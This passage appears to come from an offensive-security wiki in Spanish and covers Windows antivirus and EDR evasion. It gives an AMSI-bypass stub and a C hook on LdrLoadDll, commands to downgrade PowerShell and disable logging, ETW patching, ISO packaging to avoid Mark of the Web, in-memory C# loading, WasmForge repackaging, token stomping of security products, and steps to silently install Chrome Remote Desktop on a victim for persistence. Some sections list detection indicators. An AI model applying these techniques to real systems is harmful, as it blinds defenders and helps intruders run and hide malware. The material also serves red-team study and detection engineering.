Otro método para eludirlo, local al proceso, deja intacto el punto de entrada `AmsiScanBuffer`. En el cargador .NET de 64 bits descrito, se crea un objeto COM de AMSI a partir del CLSID `fdb00e52-a214-4aa1-8fba-4357bb0072ec`; `Marshal.GetIUnknownForObject()` devuelve el puntero a la interfaz, y la ranura de su tabla virtual en el desplazamiento `0x18` se usa como destino de la llamada de escaneo. El cargador parchea un puntero nativo de `Console.Clear()` con un pequeño stub x64, cambia esa entrada de la tabla virtual para que apunte al stub mediante `VirtualProtect()` y, después, restaura la protección de página original. Se requieren tanto un ancho de puntero de 64 bits como el diseño COM esperado; este no es un desplazamiento genérico para interfaces AMSI o compilaciones arbitrarias. Las etapas anteriores observadas son la [carga de un sidecar firmado de AppDomainManager](windows-local-privilege-escalation/dll-hijacking/#signed-appdomainmanager-type-as-a-configuration-file-gadget) y la [deserialización de RESX](../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml).<sup>[[51]](#references)</sup>

Los bytes observados del stub son `41 C7 00 01 00 00 00 33 C0 C3`: escriben **1** en el puntero de resultado en `r8` y devuelven **0** en `eax`. Por lo tanto, la afirmación descrita de que el resultado del escaneo es `AMSI_RESULT_CLEAN` (0) confunde el valor de retorno `S_OK` con la enumeración de salida. En el orden documentado de `AMSI_RESULT`, el resultado **1** es `AMSI_RESULT_NOT_DETECTED`; sigue estando por debajo del umbral de detección.<sup>[[51]](#references)[[52]](#references)[[53]](#references)</sup>

### <span class="translation-source-anchor" id="blocking-amsi-by-preventing-amsidll-load-ldrloaddll-hook"></span>Bloquear AMSI impidiendo la carga de amsi.dll (hook de LdrLoadDll)

AMSI solo se inicializa después de que `amsi.dll` se carga en el proceso actual. Un método robusto e independiente del lenguaje para eludirlo consiste en colocar un hook en modo usuario sobre `ntdll!LdrLoadDll` que devuelva un error cuando el módulo solicitado sea `amsi.dll`. Como resultado, AMSI nunca se carga y no se realizan escaneos para ese proceso.<sup>[[23]](#references)</sup>

Esquema de implementación (pseudocódigo C/C++ x64):
```c
#include <windows.h>
#include <winternl.h>

typedef NTSTATUS (NTAPI *pLdrLoadDll)(PWSTR, ULONG, PUNICODE_STRING, PHANDLE);
static pLdrLoadDll realLdrLoadDll;

NTSTATUS NTAPI Hook_LdrLoadDll(PWSTR path, ULONG flags, PUNICODE_STRING module, PHANDLE handle){
    if (module && module->Buffer){
        UNICODE_STRING amsi; RtlInitUnicodeString(&amsi, L"amsi.dll");
        if (RtlEqualUnicodeString(module, &amsi, TRUE)){
            // Pretend the DLL cannot be found → AMSI never initialises in this process
            return STATUS_DLL_NOT_FOUND; // 0xC0000135
        }
    }
    return realLdrLoadDll(path, flags, module, handle);
}

void InstallHook(){
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    realLdrLoadDll = (pLdrLoadDll)GetProcAddress(ntdll, "LdrLoadDll");
    // Apply inline trampoline or IAT patching to redirect to Hook_LdrLoadDll
    // e.g., Microsoft Detours / MinHook / custom 14‑byte jmp thunk
}
```
Notas
- Funciona por igual con PowerShell, WScript/CScript y cargadores personalizados (cualquier elemento que, de otro modo, cargaría AMSI).
- Combínalo con el envío de scripts por stdin (`PowerShell.exe -NoProfile -NonInteractive -Command -`) para evitar artefactos largos en la línea de comandos.
- Se ha observado su uso en cargadores ejecutados mediante LOLBins (p. ej., `regsvr32` que llama a `DllRegisterServer`).

La herramienta **[https://github.com/Flangvik/AMSI.fail](https://github.com/Flangvik/AMSI.fail)** también genera scripts para eludir AMSI.
La herramienta **[https://amsibypass.com/](https://amsibypass.com/)** también genera scripts para eludir AMSI evitando la detección de firmas mediante funciones definidas por el usuario y variables aleatorias, expresiones de caracteres y el uso aleatorio de mayúsculas y minúsculas en las palabras clave de PowerShell.

**Eliminar la firma detectada**

Puedes usar una herramienta como **[https://github.com/cobbr/PSAmsi](https://github.com/cobbr/PSAmsi)** y **[https://github.com/RythmStick/AMSITrigger](https://github.com/RythmStick/AMSITrigger)** para eliminar de la memoria del proceso actual la firma de AMSI detectada. Esta herramienta busca la firma de AMSI en la memoria del proceso actual y luego la sobrescribe con instrucciones NOP, eliminándola efectivamente de la memoria.

**Productos AV/EDR que usan AMSI**

Puedes encontrar una lista de productos AV/EDR que usan AMSI en **[https://github.com/subat0mik/whoamsi](https://github.com/subat0mik/whoamsi)**.

**Usar PowerShell versión 2**
Si usas PowerShell versión 2, AMSI no se cargará, así que podrás ejecutar tus scripts sin que AMSI los analice. Puedes hacerlo así:

```bash
powershell.exe -version 2
```

## <span class="translation-source-anchor" id="ps-logging"></span>Registro de PowerShell

El registro de PowerShell es una función que permite registrar todos los comandos de PowerShell ejecutados en un sistema. Esto puede ser útil para fines de auditoría y resolución de problemas, pero también puede ser un **problema para los atacantes que quieren evadir la detección**.

Para eludir el registro de PowerShell, puedes usar las siguientes técnicas:

- **Deshabilitar la transcripción y el registro de módulos de PowerShell**: Puedes usar una herramienta como [https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs](https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs) para este propósito.
- **Usar PowerShell versión 2**: Si usas PowerShell versión 2, AMSI no se cargará, así que podrás ejecutar tus scripts sin que AMSI los analice. Puedes hacerlo así: `powershell.exe -version 2`
- **Usar una sesión de PowerShell no administrada**: Usa [UnmanagedPowerShell](https://github.com/leechristensen/UnmanagedPowerShell) para alojar PowerShell sin iniciar `powershell.exe` (el enfoque que usa `powerpick` de Cobalt Strike). Esto elude los controles vinculados específicamente al proceso `powershell.exe`, pero no deshabilita por sí mismo AMSI, el registro de bloques de script ni ninguna otra defensa de PowerShell; la cobertura depende del entorno de ejecución y de la implementación del host.


## <span class="translation-source-anchor" id="obfuscation"></span>Ofuscación

> [!TIP]
> Varias técnicas de ofuscación se basan en cifrar datos, lo que aumenta la entropía del binario y facilita su detección por parte de los antivirus y los EDR. Ten cuidado con esto y, quizá, aplica el cifrado solo a secciones específicas del código que sean sensibles o deban ocultarse.

### <span class="translation-source-anchor" id="deobfuscating-confuserex-protected-net-binaries"></span>Desofuscar binarios .NET protegidos por ConfuserEx

Al analizar malware que usa ConfuserEx 2 (o bifurcaciones comerciales), es habitual encontrarse con varias capas de protección que bloquean los descompiladores y los entornos aislados.  El flujo de trabajo que se muestra a continuación **restaura un IL casi original** , que después puede descompilarse a C# con herramientas como dnSpy o ILSpy.<sup>[[10]](#references)</sup>

1.  Eliminación de la protección contra manipulaciones: ConfuserEx cifra cada *cuerpo de método* y lo descifra dentro del constructor estático del *módulo* (`<Module>.cctor`).  También modifica la suma de comprobación PE, por lo que cualquier modificación hará que el binario se bloquee.  Usa **AntiTamperKiller** para localizar las tablas de metadatos cifradas, recuperar las claves XOR y reescribir un ensamblado limpio:
   ```bash
   # https://github.com/wwh1004/AntiTamperKiller
   python AntiTamperKiller.py Confused.exe Confused.clean.exe
   ```
   El resultado contiene los 6 parámetros contra manipulaciones (`key0-key3`, `nameHash`, `internKey`), que pueden ser útiles al crear tu propio desempaquetador.

2.  Recuperación de símbolos y flujo de control: proporciona el archivo *limpio* a **de4dot-cex** (una bifurcación de de4dot compatible con ConfuserEx).
   ```bash
   de4dot-cex -p crx Confused.clean.exe -o Confused.de4dot.exe
   ```
   Opciones:
     • `-p crx` – selecciona el perfil de ConfuserEx 2
     • de4dot deshará el aplanamiento del flujo de control, restaurará los espacios de nombres, las clases y los nombres de variables originales, y descifrará las cadenas constantes.

3.  Eliminación de llamadas proxy: ConfuserEx reemplaza las llamadas directas a métodos por envoltorios ligeros (también llamados *llamadas proxy*) para dificultar aún más la descompilación. Elimínalos con **ProxyCall-Remover**:
   ```bash
   ProxyCall-Remover.exe Confused.de4dot.exe Confused.fixed.exe
   ```
   Después de este paso, deberías ver API normales de .NET, como `Convert.FromBase64String` o `AES.Create()`, en lugar de funciones envoltorio opacas (`Class8.smethod_10`, …).

4.  Limpieza manual: ejecuta el binario resultante en dnSpy y busca grandes bloques Base64 o usos de `RijndaelManaged`/`TripleDESCryptoServiceProvider` para localizar la carga útil *real* . A menudo, el malware la almacena como una matriz de bytes codificada en TLV e inicializada dentro de `<Module>.byte_0`.

La cadena anterior restablece el flujo de ejecución **sin** necesidad de ejecutar la muestra maliciosa; resulta útil al trabajar en una estación de trabajo sin conexión.

> 🛈 ConfuserEx genera un atributo personalizado llamado `ConfusedByAttribute` que puede usarse como IOC para clasificar muestras automáticamente.

#### <span class="translation-source-anchor" id="one-liner"></span>En una sola línea
```bash
autotok.sh Confused.exe  # wrapper that performs the 3 steps above sequentially
```

---

- [**InvisibilityCloak**](https://github.com/h4wkst3r/InvisibilityCloak)**: ofuscador de C#**
- [**Obfuscator-LLVM**](https://github.com/obfuscator-llvm/obfuscator): El objetivo de este proyecto es ofrecer una bifurcación de código abierto del conjunto de compilación [LLVM](http://www.llvm.org/) que permita aumentar la seguridad del software mediante la [ofuscación del código](<http://en.wikipedia.org/wiki/Obfuscation_(software)>) y la protección contra manipulaciones.
- [**ADVobfuscator**](https://github.com/andrivet/ADVobfuscator): ADVobfuscator demuestra cómo usar el lenguaje `C++11/14` para generar código ofuscado en tiempo de compilación, sin herramientas externas ni modificaciones del compilador.
- [**obfy**](https://github.com/fritzone/obfy): Añade una capa de operaciones ofuscadas generadas por el marco de metaprogramación de plantillas de C++, lo que hará un poco más difícil la tarea de quien quiera descifrar la aplicación.
- [**Alcatraz**](https://github.com/weak1337/Alcatraz): Alcatraz es un ofuscador de binarios x64 capaz de ofuscar distintos archivos PE, incluidos: .exe, .dll y .sys
- [**metame**](https://github.com/a0rtega/metame): Metame es un motor sencillo de código metamórfico para ejecutables arbitrarios.
- [**ropfuscator**](https://github.com/ropfuscator/ropfuscator): ROPfuscator es un marco de ofuscación de código de grano fino para lenguajes compatibles con LLVM que utiliza ROP (programación orientada al retorno). ROPfuscator ofusca un programa en el nivel de código ensamblador, transformando instrucciones normales en cadenas ROP y desafiando nuestra concepción natural del flujo de control normal.
- [**Nimcrypt**](https://github.com/icyguider/nimcrypt): Nimcrypt es un crypter de PE de .NET escrito en Nim.
- [**inceptor**](https://github.com/klezVirus/inceptor): Inceptor puede convertir archivos EXE/DLL existentes en shellcode y luego cargarlos

### <span class="translation-source-anchor" id="llvm-compiler-assisted-per-function-self-masking"></span>Enmascaramiento individual de funciones asistido por el compilador LLVM

En lugar de enmascarar un implante completo solo mientras está inactivo, un backend X86 de LLVM modificado puede mantener determinadas funciones enmascaradas con XOR cuando están inactivas. La prueba de concepto Function Peekaboo selecciona nombres desmanglados que contienen `REG_`, inyecta stubs de entrada y salida independientes de la posición alrededor del código máquina final y genera un único controlador de enmascaramiento compartido en `.text`; las firmas del código fuente y la convención de llamada de Windows x64 permanecen sin cambios.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="backend-control-flow-transformation"></span>Transformación del flujo de control del backend

Esto debe hacerse después de la selección y optimización de instrucciones, ya que la transformación debe abarcar **cada retorno emitido** y conocer la disposición exacta de x86. Un `MachineFunctionPass` previo a la emisión encuentra el último `MachineInstr::isReturn()`, lo elimina para que la ruta final continúe directamente con el epílogo añadido y reemplaza los retornos anteriores por `JMP_1 handler`. Conserva cualquier desmontaje de la pila o del marco generado por el compilador antes de cada retorno; redirige solo la propia instrucción de retorno.<sup>[[38]](#references)[[39]](#references)</sup>

`X86AsmPrinter::emitFunctionBodyStart()` y `emitFunctionBodyEnd()` emiten los stubs por función, mientras que `emitEndOfAsmFile()` emite el controlador. Los símbolos compartidos entre las etapas de emisión permiten que un salto del prólogo apunte a su epílogo posterior; para un `je` cercano emitido manualmente, escriba `0F 84` seguido de la expresión MC de cuatro bytes `target - address_after_je`. Las llamadas y los saltos al controlador se pueden emitir en su lugar como objetos `MCInst` (`CALL64pcrel32` y `JMP_1`). Un pase debe devolver `false` para una función no seleccionada cuando no haya realizado cambios; la PoC devuelve incorrectamente `true` en esa ruta.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="metadata-and-pre-crt-initialization"></span>Metadatos e inicialización previa al CRT

La PoC coloca una clave XOR y registros de 16 bytes que contienen un puntero a función reubicado por el cargador más una longitud en tiempo de ejecución en `.funcmeta`. Aunque el campo C es un `uint32_t`, el controlador accede a un QWORD en el desplazamiento `+8` del registro, consumiendo la longitud y su relleno, y avanza los registros en incrementos de `0x10`. Los nombres de sección PE ocupan solo ocho bytes, por lo que la búsqueda en tiempo de ejecución encuentra `.funcmet`. Un parcheador externo añade una sección ejecutable `.stub`, guarda en el stub el RVA del punto de entrada original y redirige `AddressOfEntryPoint`; el stub PIC obtiene la base de la imagen de `gs:[0x60]` → `[PEB+0x10]`, recorre las importaciones PE32+ para resolver un `VirtualProtect` ya importado y se ejecuta antes del CRT.<sup>[[38]](#references)[[39]](#references)</sup>

La inicialización establece un valor centinela en `gs:[0xE8]` y llama a todas las funciones de metadatos. Su prólogo, que permanece siempre legible, registra el inicio de la función en `gs:[0xF0]`, detecta el valor centinela y omite el cuerpo aún descifrado. A continuación, el epílogo usa `call handler`; después de que el controlador guarda 13 registros (`0x68` bytes), la dirección de retorno en `[rsp+0x68]` es el final de la función transformada, por lo que se puede escribir `end - start` en su registro de metadatos. El stub borra el valor centinela y salta a `ImageBase + original_entry_point_RVA` una vez enmascarados todos los cuerpos.<sup>[[38]](#references)[[39]](#references)</sup>

Durante una llamada normal, el prólogo llama al mismo controlador simétrico para descodificar el cuerpo. La ruta final llega al epílogo añadido, mientras que cada retorno anterior salta directamente al controlador compartido. El epílogo normal también usa `jmp handler` en lugar de `call`, de modo que, tras volver a enmascarar, el `ret` del controlador consume la dirección de retorno del llamador original y conserva el resultado de la función en `RAX`.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="masking-primitive-and-analysis-indicators"></span>Primitiva de enmascaramiento e indicadores de análisis

El controlador encuentra el registro actual, omite el prólogo visible de tamaño fijo (`0x46` bytes en esta compilación), cambia el resto a `PAGE_EXECUTE_READWRITE`, le aplica XOR byte a byte con el byte menos significativo de la clave y, a continuación, lo establece en `PAGE_EXECUTE_READ`. Por lo tanto, el mismo bucle descodifica al entrar y codifica en cada salida normal.<sup>[[38]](#references)[[39]](#references)</sup>

Entre los indicadores de alta señal de este diseño se incluyen:<sup>[[38]](#references)[[39]](#references)</sup>

- un punto de entrada dentro de una sección ejecutable `.stub` y una sección `.funcmet` que contiene una clave más punteros reubicados a `.text`;
- análisis del PEB, la tabla de importaciones y la tabla de secciones antes del CRT, seguido de llamadas a través de cada puntero de metadatos;
- prólogos PIC idénticos de `call`/`pop` y numerosos sitios de retorno redirigidos a un único controlador;
- escribe en `gs:[0xE8]`, `gs:[0xF0]` y `gs:[0xF8]`, seguido de transiciones repetidas de `VirtualProtect` y escrituras XOR byte a byte en páginas ejecutables respaldadas por la imagen.

Esto es una evasión de los escáneres de memoria, no protección criptográfica: el archivo parcheado todavía contiene el cuerpo original en claro, y un depurador puede detenerse en `VirtualProtect` o en el bucle XOR y volcar la función activa. El XOR de un solo byte, los metadatos legibles y el límite fijo `0x46` también hacen que la recuperación sin conexión sea sencilla.<sup>[[38]](#references)[[39]](#references)</sup>

> [!WARNING]
> Las ranuras TEB de la PoC son locales al subproceso, pero las páginas de código modificadas son compartidas por todo el proceso. Por tanto, las entradas concurrentes o recursivas pueden volver a alternar las instrucciones mientras otra invocación se está ejecutando; las excepciones y las salidas no locales también pueden eludir el volver a cifrar. Una implementación robusta debe sincronizar las transiciones, restaurar la protección devuelta realmente a través de `lpflOldProtect`, evitar longitudes de código auxiliar codificadas de forma fija, auditar las rutas tanto de `call` como de `jmp` para garantizar la alineación de la pila x64 y llamar a `FlushInstructionCache` después de reescribir bytes ejecutables. Microsoft responsabiliza explícitamente al llamador de mantener la coherencia de la caché de instrucciones cuando se modifica código ejecutable.<sup>[[38]](#references)[[39]](#references)[[40]](#references)</sup>

## <span class="translation-source-anchor" id="smartscreen--motw"></span>SmartScreen y MoTW

Puede que hayas visto esta pantalla al descargar algunos ejecutables de Internet y ejecutarlos.

Microsoft Defender SmartScreen es un mecanismo de seguridad diseñado para proteger al usuario final frente a la ejecución de aplicaciones potencialmente maliciosas.

<figure><img src="../images/image (664).png" alt=""><figcaption></figcaption></figure>

SmartScreen funciona principalmente mediante un enfoque basado en la reputación, lo que significa que las aplicaciones descargadas con poca frecuencia activarán SmartScreen, que alertará al usuario final e impedirá que ejecute el archivo (aunque todavía se puede ejecutar haciendo clic en Más información -> Ejecutar de todas formas).

**MoTW** (Marca de la Web) es un [flujo de datos alternativo de NTFS](<https://en.wikipedia.org/wiki/NTFS#Alternate_data_stream_(ADS)>) llamado Zone.Identifier que se crea automáticamente al descargar archivos de Internet, junto con la URL desde la que se descargaron.

<figure><img src="../images/image (237).png" alt=""><figcaption><p>Comprobación del flujo ADS Zone.Identifier de un archivo descargado de Internet.</p></figcaption></figure>

> [!TIP]
> Es importante señalar que los ejecutables firmados con un certificado de firma **de confianza** **no activarán SmartScreen**.

Una forma muy eficaz de evitar que tus cargas útiles reciban la Marca de la Web es empaquetarlas dentro de algún tipo de contenedor, como una ISO. Esto se debe a que la Marca de la Web (MOTW) **no** se puede aplicar a volúmenes **que no sean NTFS** .

<figure><img src="../images/image (640).png" alt=""><figcaption></figcaption></figure>

[**PackMyPayload**](https://github.com/mgeeky/PackMyPayload/) es una herramienta que empaqueta cargas útiles en contenedores de salida para evadir la Marca de la Web.

Ejemplo de uso:

```bash
PS C:\Tools\PackMyPayload> python .\PackMyPayload.py .\TotallyLegitApp.exe container.iso

+      o     +              o   +      o     +              o
    +             o     +           +             o     +         +
    o  +           +        +           o  +           +          o
-_-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-_-_-_-_-_-_-_,------,      o
   :: PACK MY PAYLOAD (1.1.0)       -_-_-_-_-_-_-|   /\_/\
   for all your container cravings   -_-_-_-_-_-~|__( ^ .^)  +    +
-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-__-_-_-_-_-_-_-''  ''
+      o         o   +       o       +      o         o   +       o
+      o            +      o    ~   Mariusz Banach / mgeeky    o
o      ~     +           ~          <mb [at] binary-offensive.com>
    o           +                         o           +           +

[.] Packaging input file to output .iso (iso)...
Burning file onto ISO:
    Adding file: /TotallyLegitApp.exe

[+] Generated file written to (size: 3420160): container.iso
```

Aquí tienes una demostración de cómo eludir SmartScreen empaquetando cargas útiles en archivos ISO con [PackMyPayload](https://github.com/mgeeky/PackMyPayload/)

<figure><img src="../images/packmypayload_demo.gif" alt=""><figcaption></figcaption></figure>

## ETW

Event Tracing for Windows (ETW) es un potente mecanismo de registro de Windows que permite a las aplicaciones y los componentes del sistema **registrar eventos**. Sin embargo, los productos de seguridad también pueden usarlo para supervisar y detectar actividades maliciosas.

Al igual que AMSI se deshabilita (se elude), también es posible hacer que la función **`EtwEventWrite`** del proceso en espacio de usuario regrese inmediatamente sin registrar ningún evento. Esto se logra parcheando la función en memoria para que regrese inmediatamente, lo que deshabilita de manera efectiva el registro de ETW para ese proceso.

Puedes encontrar más información en **[https://blog.xpnsec.com/hiding-your-dotnet-etw/](https://blog.xpnsec.com/hiding-your-dotnet-etw/) y [https://github.com/repnz/etw-providers-docs/](https://github.com/repnz/etw-providers-docs/)**.<sup>[[33]](#references)[[34]](#references)</sup>


## <span class="translation-source-anchor" id="c-assembly-reflection"></span>Reflexión de ensamblados de C#

La carga de binarios de C# en memoria se conoce desde hace bastante tiempo y sigue siendo una forma muy eficaz de ejecutar tus herramientas posteriores a la explotación sin que te detecte el antivirus.

Como la carga útil se cargará directamente en la memoria sin tocar el disco, solo tendremos que preocuparnos por parchear AMSI durante todo el proceso.

La mayoría de los marcos de C2 (sliver, Covenant, metasploit, CobaltStrike, Havoc, etc.) ya ofrecen la posibilidad de ejecutar ensamblados de C# directamente en memoria, pero hay distintas maneras de hacerlo:

- **Bifurcar\&Ejecutar**

Consiste en **iniciar un nuevo proceso sacrificable**, inyectar el código malicioso de postexplotación en ese nuevo proceso, ejecutarlo y, al terminar, finalizar el nuevo proceso. Esto tiene ventajas y desventajas. La ventaja del método fork and run es que la ejecución se produce **fuera** del proceso de nuestro implante Beacon. Esto significa que, si algo sale mal o se detecta durante nuestras acciones de postexplotación, hay una **probabilidad mucho mayor** de que nuestro **implante sobreviva.** La desventaja es que hay una **mayor probabilidad** de que te detecten mediante **detecciones de comportamiento**.

<figure><img src="../images/image (215).png" alt=""><figcaption></figcaption></figure>

- **En línea**

Consiste en inyectar el código malicioso de postexplotación **en su propio proceso**. De este modo, puedes evitar tener que crear un proceso nuevo y que el antivirus lo analice, pero la desventaja es que, si algo sale mal al ejecutar la carga útil, hay una **probabilidad mucho mayor** de **perder tu beacon** , ya que podría bloquearse.

<figure><img src="../images/image (1136).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Si quieres leer más sobre la carga de ensamblados de C#, consulta este artículo [https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/](https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/) y su BOF InlineExecute-Assembly ([https://github.com/xforcered/InlineExecute-Assembly](https://github.com/xforcered/InlineExecute-Assembly))

También puedes cargar ensamblados de C# **desde PowerShell**; echa un vistazo a [Invoke-SharpLoader](https://github.com/S3cur3Th1sSh1t/Invoke-SharpLoader) y al [video de S3cur3th1sSh1t](https://www.youtube.com/watch?v=oe11Q-3Akuk).

## <span class="translation-source-anchor" id="nativeaot-webassembly-repackaging-of-net-tools-wasmforge"></span>Reempaquetado de herramientas .NET en WebAssembly con NativeAOT (WasmForge)

Las técnicas habituales de `execute-assembly` conservan MSIL reconocible y, con el tiempo, inicializan un CLR. **WasmForge** cambia, en cambio, la plataforma de ejecución: migra un proyecto de C# al destino experimental NativeAOT-LLVM WASI, lo compila anticipadamente a WebAssembly e incrusta ese módulo en un host PE de Windows basado en Wazero. El proceso resultante no necesita el CLR, el JIT ni el host `dotnet` del objetivo, por lo que las reglas basadas únicamente en nombres de ensamblados administrados, la carga del CLR, AMSI o .NET ETW pierden visibilidad directa. Esta es una técnica de evasión y empaquetado, no una forma de eludir los límites de privilegios: el huésped conserva los permisos y el comportamiento observable del sistema operativo de la herramienta original.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="building-a-c-project"></span>Compilar un proyecto de C#

La ruta de compilación recomendada es el entorno Docker del proyecto, ya que incluye el SDK de .NET 10, la carga de trabajo NativeAOT-LLVM, WASI SDK 24.0, el enlazador y las dependencias de firma. Se detecta automáticamente un `.csproj`; la compilación de un solo paso realiza la migración, aplica parches de compatibilidad, compila a WASM, genera el PE y lo firma.<sup>[[45]](#references)</sup>

```bash
# From the WasmForge repository
make docker-build
make docker-run DOCKER_SRC=/path/to/Seatbelt DOCKER_PROJECT=seatbelt

# Equivalent direct build when all prerequisites are installed
GOOS=windows GOARCH=amd64 ./wasmforge build --win32-apis \
  -o seatbelt.exe /path/to/Seatbelt/Seatbelt/
```

Para solucionar problemas o revisar el código generado, divide el proceso en `wasmforge dotnet-migrate <dir>`, `wasmforge dotnet-patch <dir>`, `dotnet publish -c Release -r wasi-wasm` y un paso final `wasmforge build --wasm <module> --nativeaot --win32-apis -o <output.exe>`. La imagen de compilación también utiliza un envoltorio `wasm-component-ld` para evitar la codificación de componentes de WASI Preview 2 y generar el módulo sencillo que espera el entorno de ejecución integrado.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="bridging-wasm32-c-to-x64-win32"></span>Conectar C# wasm32 con x64 Win32

No se trata de una recompilación transparente. NativeAOT-WASI no incluye o modifica características de la BCL orientadas a Windows, y un huésped wasm32 normalmente asigna espacios de puntero de cuatro bytes, mientras que las API de x64 pueden devolver punteros de ocho bytes. WasmForge aborda ambos problemas con las siguientes capas generadas:<sup>[[44]](#references)</sup>

1. Un parcheador de código fuente corrige diferencias semánticas específicas de AOT y redirige las llamadas no compatibles al registro, las tuberías, WMI, la identidad, los servicios de directorio, las versiones de archivos, LSA y otras similares a las funciones auxiliares `Wf*`.
2. Un analizador de P/Invoke genera asignaciones `DirectPInvoke` de NativeAOT, de modo que las llamadas `[DllImport]` se vinculan a símbolos de puente C enlazados, en lugar de cargar dinámicamente la DLL declarada dentro del entorno invitado.
3. Los punteros vinculados al host usan `ulong` en C# y `uint64_t` en C. Un despachador genérico reenvía la llamada al controlador Win32 del host; una `out8_mask` marca las ranuras de salida genuinas de ocho bytes cuyos bits superiores deben conservarse. Las salidas con formato wasm32 no marcadas usan protección mediante captura y restauración para evitar que una escritura x64 corrompa los cuatro bytes adyacentes.
4. Los puentes dedicados del host gestionan operaciones que no encajan en el despacho genérico de llamadas al sistema, como el acceso a la caché de tickets de LSA, las operaciones de Kerberos/BCrypt con resultados estructurados, el tráfico TCP con KDC y las consultas LDAP.

Por ejemplo, un contenedor para `version.dll!VerQueryValueW` pasa cuatro direcciones del host y establece los bits 2 y 3 (`0xC`), porque el puntero al valor y la longitud son ranuras de salida de ocho bytes. El contenedor en sí sigue siendo genérico y delega el nombre de la DLL, el nombre de la exportación, los argumentos y la máscara a `wf_call_v2`; el host traduce los punteros e invoca la API nativa.<sup>[[44]](#references)</sup>

```c
uint32_t version_VerQueryValueW_v2(uint64_t block, uint64_t subblock,
    uint64_t value_out, uint64_t length_out) {
    return (uint32_t)wf_call_v2("version.dll", "VerQueryValueW", 4,
        0xC, block, subblock, value_out, length_out);
}
```

### <span class="translation-source-anchor" id="limitations-and-detection-pivots"></span>Limitaciones y vectores de detección

El código que depende mucho de la reflexión, la carga dinámica de ensamblados, las devoluciones de llamada nativas arbitrarias y las estructuras x64 complejas devueltas a la memoria WASM pueden seguir requiriendo parches específicos para cada herramienta o fallar por completo. Los sockets genéricos de WASI Preview 2 también pueden terminar en stubs que no hacen nada, por lo que las herramientas compatibles usan adaptadores del host específicos del protocolo. Valide cada comando con una compilación nativa en lugar de dar por sentada la paridad de funciones.<sup>[[44]](#references)[[45]](#references)</sup>

La técnica cambia la telemetría, pero no vuelve invisible la carga útil. La detección puede centrarse en un PE que contenga o materialice un módulo WASM, el comportamiento de un entorno de ejecución similar a Wazero, la asignación y copia inusuales de memoria entre el host y el entorno invitado, el despacho directo genérico de Win32, anomalías en la firma y los recursos del PE, además de las llamadas a la API y el tráfico de red resultantes. Por lo tanto, la ausencia de eventos de carga de CLR, AMSI o ETW de .NET no debe considerarse una prueba de que un proceso sea benigno.<sup>[[44]](#references)</sup>

## <span class="translation-source-anchor" id="using-other-programming-languages"></span>Uso de otros lenguajes de programación

Como se propone en [**https://github.com/deeexcee-io/LOI-Bins**](https://github.com/deeexcee-io/LOI-Bins), es posible ejecutar código malicioso usando otros lenguajes si se da acceso a la máquina comprometida **al entorno del intérprete instalado en el recurso compartido SMB controlado por el atacante**.

Al permitir el acceso a los binarios del intérprete y al entorno en el recurso compartido SMB, se puede **ejecutar código arbitrario en estos lenguajes dentro de la memoria** de la máquina comprometida.

El repositorio indica: Defender sigue analizando los scripts, pero al utilizar Go, Java, PHP, etc., tenemos **más flexibilidad para eludir las firmas estáticas**. Las pruebas con scripts de shell inverso aleatorios y sin ofuscar en estos lenguajes han dado buenos resultados.

## <span class="translation-source-anchor" id="webassembly-re-hosting-for-static-analysis-evasion"></span>Rehospedaje de WebAssembly para evadir el análisis estático

<a id="bridging-linear-memory-to-native-apis"></a>
<a id="per-build-wasm-vm-polymorphism"></a>
<a id="camouflaging-the-outer-go-executable"></a>

{{#ref}}
virtualized-payload-execution.md#webassembly-re-hosting-for-static-analysis-evasion
{{#endref}}

## <span class="translation-source-anchor" id="tokenstomping"></span>Manipulación de tokens

La manipulación de tokens altera el token de acceso de un producto de seguridad, como un EDR o un antivirus. Reducir los privilegios del token puede dejar el proceso en ejecución, a la vez que le impide realizar acciones privilegiadas de inspección o corrección.

Para evitarlo, Windows podría **impedir que procesos externos** obtuvieran controladores de los tokens de los procesos de seguridad.

- [**https://github.com/pwn1sher/KillDefender/**](https://github.com/pwn1sher/KillDefender/)
- [**https://github.com/MartinIngesen/TokenStomp**](https://github.com/MartinIngesen/TokenStomp)
- [**https://github.com/nick-frischkorn/TokenStripBOF**](https://github.com/nick-frischkorn/TokenStripBOF)

## <span class="translation-source-anchor" id="using-trusted-software"></span>Uso de software de confianza

### <span class="translation-source-anchor" id="chrome-remote-desktop"></span>Escritorio remoto de Chrome

Como se describe en [**esta publicación del blog**](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide), es fácil simplemente implementar Chrome Remote Desktop en el PC de una víctima y luego usarlo para tomar el control y mantener la persistencia:<sup>[[35]](#references)</sup>
1. Descárgalo desde https://remotedesktop.google.com/, haz clic en «Set up via SSH» y luego haz clic en el archivo MSI para Windows para descargarlo.
2. Ejecuta el instalador de forma silenciosa en el equipo de la víctima (se requieren permisos de administrador): `msiexec /i chromeremotedesktophost.msi /qn`
3. Vuelve a la página de Chrome Remote Desktop y haz clic en Siguiente. El asistente te pedirá que autorices la operación; haz clic en el botón Autorizar para continuar.
4. Ejecuta el comando proporcionado con los ajustes necesarios: `"%PROGRAMFILES(X86)%\Google\Chrome Remote Desktop\CurrentVersion\remoting_start_host.exe" --code="YOUR_UNIQUE_CODE" --redirect-url="https://remotedesktop.google.com/_/oauthredirect" --name=%COMPUTERNAME% --pin=111111` (el parámetro `--pin` establece el PIN sin usar la interfaz gráfica).
 

## <span class="translation-source-anchor" id="advanced-evasion"></span>Evasión avanzada

{{#ref}}
virtualized-payload-execution.md
{{#endref}}

